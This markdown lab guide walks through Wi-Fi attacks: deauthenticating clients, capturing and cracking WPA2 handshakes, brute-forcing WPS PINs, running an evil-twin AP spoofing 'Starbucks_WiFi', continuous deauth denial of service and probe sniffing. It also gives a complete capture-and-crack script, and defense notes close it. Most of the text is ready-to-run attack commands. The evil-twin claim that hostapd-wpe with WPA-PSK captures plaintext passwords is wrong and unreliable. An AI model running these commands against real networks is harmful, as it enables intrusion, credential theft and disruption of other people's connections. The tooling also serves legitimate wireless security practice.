# Wireless Attacks — Local Lab

## Overview

Practice wireless attacks against your **own** access point and devices. Requires a Wi-Fi adapter that supports monitor mode and packet injection (Alfa AWUS036ACH, Panda PAU09, etc.).

**WARNING: Only attack your own network and devices. Attacking other networks is a crime.**

---

## 1. Hardware Check & Preparation

### Verify adapter capabilities

```bash
# Check supported modes — must include "monitor"
iw list | grep -A 10 "Supported interface modes"
# Look for: * monitor

# Check your wireless interface name
iw dev
# Usually wlan0, wlp3s0, etc.
```

### Enable monitor mode

```bash
# Take the interface down
sudo ip link set wlan0 down

# Switch to monitor mode
sudo iw dev wlan0 set type monitor

# Bring it back up
sudo ip link set wlan0 up

# Verify — type should be "monitor"
iw dev wlan0 info

# Kill interfering processes
sudo airmon-ng check kill
```

### Return to managed mode

```bash
sudo ip link set wlan0 down
sudo iw dev wlan0 set type managed
sudo ip link set wlan0 up
sudo systemctl restart NetworkManager
```

### Install tools

```bash
sudo apt install -y aircrack-ng reaver bully hcxtools
```

---

## 2. Network Scanning — Find Targets

### Scan with airodump-ng

```bash
# Scan all networks and clients on all channels
sudo airodump-ng wlan0

# Scan a specific channel (faster, less hopping)
sudo airodump-ng -c 6 wlan0

# Scan only 2.4GHz or 5GHz
sudo airodump-ng --band abg wlan0
```

### Columns explained

| Column | Meaning |
|---|---|
| BSSID | AP MAC address |
| PWR | Signal strength (higher = closer) |
| CH | Channel |
| ENC | Encryption (WPA2, WPA3, WEP, OPN) |
| AUTH | Authentication (PSK, MGT) |
| ESSID | Network name |

---

## 3. WPA2 Handshake Capture & Cracking

### Step 1 — Target a specific AP

```bash
# Lock onto one channel and one BSSID, save to file
sudo airodump-ng -c 6 --bssid AA:BB:CC:DD:EE:FF -w handshake wlan0
```

### Step 2 — Deauth a client to capture handshake

```bash
# In a second terminal — send deauth packets to force reconnection
sudo aireplay-ng -0 3 -a AA:BB:CC:DD:EE:FF -c CLIENT_MAC wlan0

# -0 3 = send 3 deauth packets (enough for a laptop, phones may need more)

# Or broadcast deauth (deauths ALL clients from the AP)
sudo aireplay-ng -0 5 -a AA:BB:CC:DD:EE:FF wlan0
```

### Step 3 — Verify handshake captured

```bash
# In airodump, look for: "WPA handshake: AA:BB:CC:DD:EE:FF" in the top-right

# Or check the capture file
aircrack-ng handshake-01.cap
# Should show: "(1 handshake)" or "WPA (1 handshake)"
```

### Step 4 — Crack with wordlist

```bash
# With aircrack-ng
aircrack-ng -w /usr/share/wordlists/rockyou.txt handshake-01.cap

# With hashcat (GPU-accelerated — much faster)
# First convert the capture to hashcat format (hc22000)
hcxpcapngtool -o hash.hc22000 -E essidlist handshake-01.cap

# Crack with hashcat (mode 22000 = WPA-EAPOL)
hashcat -m 22000 hash.hc22000 /usr/share/wordlists/rockyou.txt

# Check crack result
hashcat -m 22000 hash.hc22000 --show
```

### Verify the process

```bash
# On your own AP, set password to "testpassword123"
# Follow steps 1-4 above
# Verify aircrack-ng finds "testpassword123"
```

---

## 4. WPS PIN Attack

Many routers have WPS enabled with an 8-digit PIN that can be brute-forced in hours.

### Scan for WPS-enabled APs

```bash
sudo wash -i wlan0

# Output columns: BSSID, Channel, RSSI, WPS Version, WPS Locked, ESSID
# Look for "WPS Locked: No"
```

### Brute force the WPS PIN with Reaver

```bash
# Full brute force — can take hours
sudo reaver -i wlan0 -b AA:BB:CC:DD:EE:FF -vv

# With Pixie Dust attack (offline PIN recovery — much faster on vulnerable chipsets)
sudo reaver -i wlan0 -b AA:BB:CC:DD:EE:FF -K 1 -vv

# With specific channel (faster)
sudo reaver -i wlan0 -b AA:BB:CC:DD:EE:FF -c 6 -vv

# Resume a previous session
sudo reaver -i wlan0 -b AA:BB:CC:DD:EE:FF -s reaver-session-file.wpc
```

### Alternative: Bully

```bash
sudo bully wlan0 -b AA:BB:CC:DD:EE:FF -v 3
```

### If WPS is locked (rate limited)

```bash
# Wait 30-60 seconds between attempts
sudo reaver -i wlan0 -b AA:BB:CC:DD:EE:FF --lock-delay=60 -vv

# Or use bully's default built-in delay
sudo bully wlan0 -b AA:BB:CC:DD:EE:FF -L 60 -v 3
```

---

## 5. Evil Twin Attack (hostapd-wpe)

Create a fake AP with the same SSID as a legitimate one. When clients connect and enter the password, capture it.

### Install hostapd-wpe

```bash
# hostapd-wpe is not in standard Ubuntu repos — compile from source
sudo apt install -y build-essential libssl-dev libnl-3-dev libnl-genl-3-dev pkg-config
git clone https://github.com/aircrack-ng/hostapd-wpe
cd hostapd-wpe/hostapd
make
# Binary is at hostapd-wpe/hostapd/hostapd-wpe
```

### Or install from Kali package (if on Kali)

```bash
sudo apt install -y hostapd-wpe
```

### Create Evil Twin config

```bash
cat > /tmp/hostapd-wpe.conf <<'EOF'
interface=wlan0
driver=nl80211
ssid=Starbucks_WiFi
hw_mode=g
channel=6
wpa=2
wpa_key_mgmt=WPA-PSK
wpa_pairwise=CCMP
rsn_pairwise=CCMP
wpa_passphrase=fakepass
EOF
```

### Run the Evil Twin

```bash
sudo hostapd-wpe /tmp/hostapd-wpe.conf
# When clients connect and enter their Wi-Fi password, they appear as:
# username: chall-response, and the plaintext password is cracked on the spot
```

### Deauth clients from the real AP (drives them to your fake)

```bash
# Continuous deauth from real AP
sudo aireplay-ng -0 0 -a REAL_AP_BSSID wlan0
# Ctrl+C to stop
```

---

## 6. Deauth Attack (Denial of Service)

### Using aireplay-ng

```bash
# Deauth a specific client from an AP
sudo aireplay-ng -0 10 -a AA:BB:CC:DD:EE:FF -c CLIENT_MAC wlan0

# Continuous deauth (all clients from this AP)
sudo aireplay-ng -0 0 -a AA:BB:CC:DD:EE:FF wlan0

# Broadcast deauth to ALL APs on the channel
sudo aireplay-ng -0 0 -e "TargetSSID" wlan0
```

### Verify deauth works

```bash
# On target device, watch the Wi-Fi connection drop and reconnect
# On attacker, airmonitor shows the client disconnecting and re-associating
```

---

## 7. Probe Request Sniffing

```bash
# Enable monitor mode first, then capture all probe requests
sudo tcpdump -i wlan0 -e -n -s 256 'type mgt subtype probe-req'

# Extract just the SSIDs being requested
sudo tcpdump -i wlan0 -e -n -s 256 'type mgt subtype probe-req' 2>/dev/null | \
  grep -oP 'Probe Request \([^)]+\)' | sort -u

# Save to file for analysis
sudo tcpdump -i wlan0 -e -n -s 256 'type mgt subtype probe-req' -w probes.pcap
```

This reveals everywhere nearby devices have previously connected — useful for OSINT.

---

## 8. Full Attack Workflow Script

```bash
#!/bin/bash
# Capture and crack your own WPA2 network

INTERFACE="wlan0"
BSSID="$1"
CHANNEL="$2"
WORDLIST="/usr/share/wordlists/rockyou.txt"

if [ -z "$BSSID" ] || [ -z "$CHANNEL" ]; then
    echo "Usage: $0 <BSSID> <CHANNEL>"
    echo "Example: $0 AA:BB:CC:DD:EE:FF 6"
    exit 1
fi

# Enable monitor mode
sudo ip link set "$INTERFACE" down
sudo iw dev "$INTERFACE" set type monitor
sudo ip link set "$INTERFACE" up

# Capture on target channel
echo "[*] Capturing on channel $CHANNEL for $BSSID..."
sudo airodump-ng -c "$CHANNEL" --bssid "$BSSID" -w lab "$INTERFACE" &
DUMP_PID=$!
sleep 8

# Send deauth
echo "[*] Sending deauth to capture handshake..."
sudo aireplay-ng -0 5 -a "$BSSID" "$INTERFACE"
sleep 5

# Stop capture
sudo kill "$DUMP_PID" 2>/dev/null
sleep 1

# Check for handshake
echo "[*] Checking for handshake..."
aircrack-ng lab-01.cap 2>&1 | grep -E "(handshake|WPA)"

# Crack if found
if aircrack-ng lab-01.cap 2>&1 | grep -q "handshake"; then
    echo "[*] Handshake captured! Cracking..."
    aircrack-ng -w "$WORDLIST" lab-01.cap
else
    echo "[-] No handshake found. Run again with more deauth packets."
fi
```

---

## Tools Summary

| Tool | Purpose |
|---|---|
| `airodump-ng` | Wi-Fi scanning and packet capture |
| `aireplay-ng` | Packet injection (deauth, fake auth) |
| `aircrack-ng` | WEP/WPA password cracking |
| `airmon-ng` | Monitor mode management |
| `reaver` / `bully` | WPS PIN brute force |
| `wash` | WPS AP scanner |
| `hostapd-wpe` | Evil twin AP with credential capture |
| `hcxpcapngtool` | Convert pcap to hashcat format |
| `hashcat` | GPU-accelerated cracking |
| `mdk4` | Advanced Wi-Fi attacks (DoS, beacon flood) |

---

## Defense Notes

- **Use WPA3** — not vulnerable to handshake cracking (uses SAE/Dragonfly instead of 4-way handshake)
- **Disable WPS entirely** — prevents PIN brute force (check router admin panel)
- **Enable 802.11w (PMF)** — prevents deauth/disassociation attacks
- **Use a strong, long Wi-Fi passphrase** — 20+ random characters resist wordlist attacks
- **Reduce transmit power** — makes your AP harder to target from a distance
- **Monitor for rogue APs** with same SSID — detect evil twin attacks
- **Change default router credentials** and disable remote admin
